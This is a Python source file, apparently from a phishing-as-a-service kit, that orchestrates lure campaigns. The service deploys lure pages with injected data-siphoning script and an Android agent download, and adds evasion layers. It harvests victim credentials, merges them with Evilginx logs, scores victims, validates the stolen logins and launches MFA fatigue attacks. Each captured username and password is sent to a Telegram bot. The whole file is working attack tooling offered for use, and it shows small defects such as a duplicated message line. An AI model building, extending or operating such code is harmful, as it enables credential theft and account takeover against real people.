"""
Phishing Application Service: Orchestrates phishing campaigns and lures.
"""
import logging
from typing import Dict, Any, List, Optional
from pathlib import Path
from src.domain.phishing.phishing_domain import CerberusValidator, HydraEngine, ZeusEngine
from src.domain.phishing.instrumentation import LureInstrumenter

class PhishingService:
    """
    Application Service to orchestrate phishing operations.
    Follows DDD principles by delegating domain logic to domain services.
    """
    
    def __init__(self, cerberus: CerberusValidator, hydra: HydraEngine, zeus: ZeusEngine, instrumenter: LureInstrumenter, analysis=None):
        self.cerberus = cerberus
        self.hydra = hydra
        self.zeus = zeus
        self.instrumenter = instrumenter
        self.analysis = analysis # Added for Victim Scoring
        self.active_lures: List[Dict[str, str]] = []
        self.captured_credentials: List[Dict[str, Any]] = []
        self.ragnarok_extractions: List[Dict[str, Any]] = []
        self.active_mission: Dict[str, Any] = {
            "status": "idle",
            "lure_url": None,
            "target_url": None
        }
        # Project HYDRA MULTI-HEAD: Campaign Registry
        # Maps subdomain -> Campaign Data
        self.campaigns: Dict[str, Dict[str, Any]] = {}
        
    def restore_state(self, config_service: Any):
        """Restores mission state from config."""
        self.active_mission["status"] = config_service.get("active_mission_status", "idle")
        self.active_mission["lure_url"] = config_service.get("active_mission_lure", None)
        self.active_mission["target_url"] = config_service.get("active_mission_target", None)
        self._load_campaigns() # Restore HYDRA Registry
        logging.info(f"[*] PhishingService: State restored ({self.active_mission['status']})")

    def set_mission_state(self, status: str, lure_url: str = None, target_url: str = None):
        """Updates the global mission state for persistence across sessions."""
        from src.application.hub import hub
        if status: 
            self.active_mission["status"] = status
            hub.config.set("active_mission_status", status)
        if lure_url: 
            self.active_mission["lure_url"] = lure_url
            hub.config.set("active_mission_lure", lure_url)
        if target_url: 
            self.active_mission["target_url"] = target_url
            hub.config.set("active_mission_target", target_url)
            
        logging.info(f"[*] PhishingService: Mission state updated to {status} (Lure: {lure_url})")

    def get_mission_state(self) -> Dict[str, Any]:
        """Returns the current active mission state."""
        return self.active_mission

    def add_ragnarok_extraction(self, extraction: Dict[str, Any]):
        """Stores an autonomous extraction from Project RAGNAROK."""
        from datetime import datetime
        if "ts" not in extraction:
            extraction["ts"] = datetime.now().isoformat()
        self.ragnarok_extractions.append(extraction)
        logging.info(f"[+] ⚡️ PhishingService: Autonomous extraction stored.")
        
    def _save_campaigns(self):
        """Persists the campaign registry to disk (Production Persistence)."""
        import json
        try:
             app_base = Path(__file__).parent.parent.parent
             reg_file = app_base / "campaign_registry.json"
             with open(reg_file, 'w') as f:
                 json.dump(self.campaigns, f, indent=4)
        except Exception as e:
             logging.error(f"HYDRA: Failed to save registry: {e}")

    def _load_campaigns(self):
        """Hydrates campaign registry from disk."""
        import json
        try:
             app_base = Path(__file__).parent.parent.parent
             reg_file = app_base / "campaign_registry.json"
             if reg_file.exists():
                 with open(reg_file, 'r') as f:
                     self.campaigns = json.load(f)
                 logging.info(f"[*] HYDRA: Restored {len(self.campaigns)} active campaigns.")
        except Exception as e:
             logging.error(f"HYDRA: Failed to load registry: {e}")

    def deploy_custom_lure(self, html: str, bypass_instance: Any, target_context: Optional[Dict[str, Any]] = None, filename: str = None, subdomain: str = None) -> str:
        """
        Orchestrates the instrumentation and deployment of a custom lure.
        
        Args:
            html: Raw HTML content.
            bypass_instance: Instance of BypassService to apply structural evasion.
            
        Returns:
            The URL of the deployed lure.
        """
        logging.info("[*] 🚀 PhishingService: Deploying custom lure...")

        from src.application.hub import hub # Local import to avoid cycle
        from src.application.hub import hub # Local import to avoid cycle
        
        # Determine Lure Filename and URL
        from werkzeug.utils import secure_filename
        if filename:
             safe_name = secure_filename(filename)
             if not safe_name.endswith(".html"): safe_name += ".html"
        else:
             safe_name = "custom_lure.html"
             
        lure_url = f"/{safe_name}"

        if hub.config.get("performance_debug_mode", False):
            logging.warning("[*] 🔥 PhishingService: [DEBUG_MODE] Skipping all domain instrumentations.")
            base_path = Path(__file__).parent.parent.parent
            for folder in ['public', 'dist']:
                target = base_path / 'src' / 'web' / 'client' / folder / safe_name
                if target.parent.exists():
                    with open(target, 'w', encoding='utf-8') as f:
                        f.write(html)
            self.set_mission_state("active", lure_url=lure_url)
            return lure_url

        # 1. Standard Instrumentation (Domain Layer)
        from src.application.hub import hub # Local import to avoid cycle
        ragnarok_payload = None
        if hub.config.get("ragnarok_enabled", False):
            # Generate the callback URL (usually our own API)
            callback_url = "/api/phisher/ragnarok/siphon"
            ragnarok_payload = hub.ragnarok.generate_siphon_js(callback_url)
            
            # If Android Intercept is also enabled
            if hub.config.get("ragnarok_android_intercept", False):
                download_url = "/api/phisher/ragnarok/android/agent"
                ragnarok_payload += hub.ragnarok.generate_android_lure(download_url)
                
        instrumented = self.instrumenter.instrument(html, ragnarok_payload=ragnarok_payload)
        
        # 2. Bypass Instrumentation (Orchestrated)
        # Note: We pass bypass_instance from hub to avoid circular dependencies
        from src.application.hub import hub # Local import if needed
        use_phantom = hub.config.get("ghost_dom_enabled", False)
        use_titan = hub.config.get("titan_mode_enabled", False)
        
        final_html = bypass_instance.instrument_lure(
            instrumented,
            use_phantom=use_phantom,
            use_titan=use_titan,
            use_randomization=use_phantom or use_titan
        )
        
        # Project SILENCER: Inject AI-Exclusion Meta Tags (Layer 2.5)
        if "</head>" in final_html:
            meta_tag = '<meta name="robots" content="noai, noimageai">\n'
            final_html = final_html.replace("</head>", f"{meta_tag}</head>", 1)
        
        # 3. OVERLORD PhaaS Instrumentation (Application Layer)
        final_html = hub.overlord.instrument_phaas_lure(final_html, hub.config.all_settings)
        
        # 4. PROJECT APEX: Cognitive Warfare (Application Layer)
        final_html = hub.apex.apply_apex_tactics(final_html, hub.config.all_settings)
        
        # 6. PROJECT CHAMELEON-X: Dynamic Adaptation (Context Layer)
        if target_context:
            final_html = hub.chameleon.adapt_lure(final_html, target_context, hub.siren)
        
        # 5. Persistence (Infrastructure concern handled in Application Layer)
        base_path = Path(__file__).parent.parent.parent
        for folder in ['public', 'dist']:
            target = base_path / 'src' / 'web' / 'client' / folder / 'custom_lure.html'
            if target.parent.exists():
                with open(target, 'w', encoding='utf-8') as f:
                    f.write(final_html)
        
        # 5. Persistence & Multi-Head Registration
        base_path = Path(__file__).parent.parent.parent
        
        # If Subdomain provided (HYDRA MULTI-HEAD)
        if subdomain:
             # Sanitize subdomain
             safe_sub = "".join(c for c in subdomain if c.isalnum() or c in "-").lower()
             lure_path = f"lures/{safe_sub}.html"
             
             # Create lures directory if needed
             lures_dir = base_path / 'src' / 'web' / 'client' / 'public' / 'lures'
             lures_dir.mkdir(exist_ok=True, parents=True)
             
             target = lures_dir / f"{safe_sub}.html"
             with open(target, 'w', encoding='utf-8') as f:
                 f.write(final_html)
                 
             # Register Campaign
             self.campaigns[safe_sub] = {
                 "subdomain": safe_sub,
                 "lure_path": f"/lures/{safe_sub}.html",
                 "target": target_context.get("company", "Unknown") if target_context else "Custom",
                 "status": "active",
                 "created_at": datetime.now().isoformat()
             }
             lure_url = f"http://{safe_sub}.YOUR_DOMAIN.com" # Conceptual
             logging.info(f"[*] HYDRA: Registered campaign '{safe_sub}' -> {lure_path}")
             self._save_campaigns() # Persist State
             return lure_url

        # Legacy / Single Mode
        for folder in ['public', 'dist']:
            target = base_path / 'src' / 'web' / 'client' / folder / safe_name
            if target.parent.exists():
                with open(target, 'w', encoding='utf-8') as f:
                    f.write(final_html)
        
        self.set_mission_state("active", lure_url=lure_url)
        return lure_url

    def get_campaign_for_subdomain(self, host: str) -> Optional[str]:
        """Resolves a hostname to a lure path."""
        # host = "bdo.dissectx.com" -> subdomain = "bdo"
        try:
             parts = host.split('.')
             if len(parts) >= 3: # subdomain.domain.tld
                 sub = parts[0]
                 if sub in self.campaigns:
                     return self.campaigns[sub]["lure_path"]
        except: pass
        return None

    def capture_credential(self, username: str = None, password: str = None, source: str = "UNKNOWN", fields: Dict[str, Any] = None):
        """Standardizes and stores a new captured credential."""
        from datetime import datetime
        
        # If fields provided, use them to infer U/P if missing
        if fields and not username:
             username = fields.get("username") or fields.get("user") or fields.get("email") or ""
        if fields and not password:
             password = fields.get("password") or fields.get("pass") or ""

        cred = {
            "username": username,
            "password": password,
            "fields": fields or {},
            "source": source,
            "type": "credential",
            "timestamp": datetime.now().isoformat(),
            "captured_at": datetime.now().isoformat()
        }
        
        # Project VICTIM_SCORE
        if self.analysis:
            # Look for fingerprint in fields
            fp = fields.get("fingerprint", {})
            if not fp and "meta" in fields: fp = fields.get("meta", {})
            
            score = self.analysis.calculate_victim_score(fp)
            cred["victim_score"] = score
        else:
             cred["victim_score"] = 0

        self.captured_credentials.append(cred)
        logging.info(f"[+] PhishingService: Captured {username} from {source}")

        # Project EXODUS: Real-time Notifications
        from threading import Thread
        Thread(target=self._send_telegram_alert, args=(cred,)).start()

    def get_captured_credentials(self) -> List[Dict[str, Any]]:
        """Retrieves all captured credentials (from memory and Evilginx JSON)."""
        import json
        from datetime import datetime
        
        # 1. Fetch from memory
        creds = list(self.captured_credentials)
        
        # 2. Fetch from Evilginx logs (on VPS)
        app_base = Path(__file__).parent.parent.parent
        creds_file = app_base / "evilginx2" / "build" / "log" / "captured_creds.json"
        
        if creds_file.exists():
            try:
                with open(creds_file, 'r') as f:
                    file_creds = json.load(f)
                    # Convert file format to dashboard format if needed
                    for fc in file_creds:
                        # Deduplication: Only skip if EXACT timestamp and creds match (to avoid memory/file overlap)
                        # Otherwise, allow same creds at different times
                        exists = any(
                            c.get("username") == fc.get("username") and 
                            c.get("password") == fc.get("password") and
                            c.get("timestamp") == fc.get("timestamp")
                            for c in creds
                        )
                        if not exists:
                            creds.append({
                                "username": fc.get("username"),
                                "password": fc.get("password"),
                                "fields": fc.get("fields", {}),
                                "source": fc.get("source", "evilginx"),
                                "type": fc.get("type", "credential"),
                                "data": fc.get("data", ""),
                                "timestamp": fc.get("timestamp") or datetime.now().isoformat(),
                                "captured_at": fc.get("timestamp") or datetime.now().isoformat()
                            })
            except Exception as e:
                logging.error(f"[-] PhishingService: Error reading creds file: {e}")

        # Sort by timestamp (newest first)
        creds.sort(key=lambda x: x.get("captured_at", ""), reverse=True)
        return creds

    def validate_creds(self, username: str, password: str) -> Dict[str, str]:
        """Validates credentials via Cerberus domain service."""
        logging.info(f"[*] PhishingService: Requesting validation for {username}")
        return self.cerberus.validate(username, password)

    def start_zeus_attack(self, target: str, type: str) -> bool:
        """Launches a Zeus MFA fatigue attack."""
        attack_id = target # Use target as ID for easy frontend lookup
        
        # We need a password for Zeus to "fatigue" the login
        # Usually we use the most recently captured password for this target
        password = "PASSWORD_STUB"
        for cred in reversed(self.captured_credentials):
            if cred["username"] == target:
                password = cred["password"]
                break
                
        logging.info(f"[*] PhishingService: Launching Zeus attack on {target}")
        return self.zeus.start_attack(attack_id, target, password, type)

    def stop_zeus_attack(self, target: str) -> bool:
        """Stops a running Zeus attack."""
        logging.info(f"[*] PhishingService: Stopping Zeus attack on {target}")
        return self.zeus.stop_attack(target)

    def get_campaign_status(self) -> Dict[str, Any]:
        """Provides a unified view of all phishing activities."""
        return {
            "zeus_attacks": self.zeus.get_status(),
            "hydra_health": self.hydra.check_health(),
            "active_lures_count": len(self.active_lures) + len(self.campaigns),
            "total_captured": len(self.captured_credentials),
            "campaigns": self.campaigns
        }

    def _send_telegram_alert(self, cred: Dict[str, Any]):
        """Executes Project EXODUS notification logic."""
        import requests
        from src.application.hub import hub

        token = hub.config.get("telegram_bot_token")
        chat_id = hub.config.get("telegram_chat_id")
        
        if not token or not chat_id: return

        try:
            # Format message
            msg = f"🎣 <b>PROJECT EXODUS: NEW CAPTURE</b>\n"
            msg += f"<b>Source:</b> {cred.get('source', 'UNKNOWN').upper()}\n"
            msg += f"<b>User:</b> <code>{cred.get('username', 'N/A')}</code>\n"
            msg += f"<b>Pass:</b> <code>{cred.get('password', 'N/A')}</code>\n"
            
            fields = cred.get('fields', {})
            if fields:
                msg += "\n<b>Additional Data:</b>\n"
                for k, v in fields.items():
                   msg += f"• <b>{k}:</b> <code>{v}</code>\n"
            
                   msg += f"• <b>{k}:</b> <code>{v}</code>\n"
            
            score = cred.get('victim_score', 0)
            score_emoji = "🟢" if score > 70 else "🟡" if score > 40 else "🔴"
            msg += f"\n<b>Victim Score:</b> {score_emoji} <code>{score}/100</code>\n"

            msg += f"\n<i>Timestamp: {cred.get('captured_at')}</i>"

            url = f"https://api.telegram.org/bot{token}/sendMessage"
            payload = {"chat_id": chat_id, "text": msg, "parse_mode": "HTML"}
            requests.post(url, json=payload, timeout=5)
            
        except Exception as e:
            logging.error(f"EXODUS: Telegram Alert Failed: {e}")
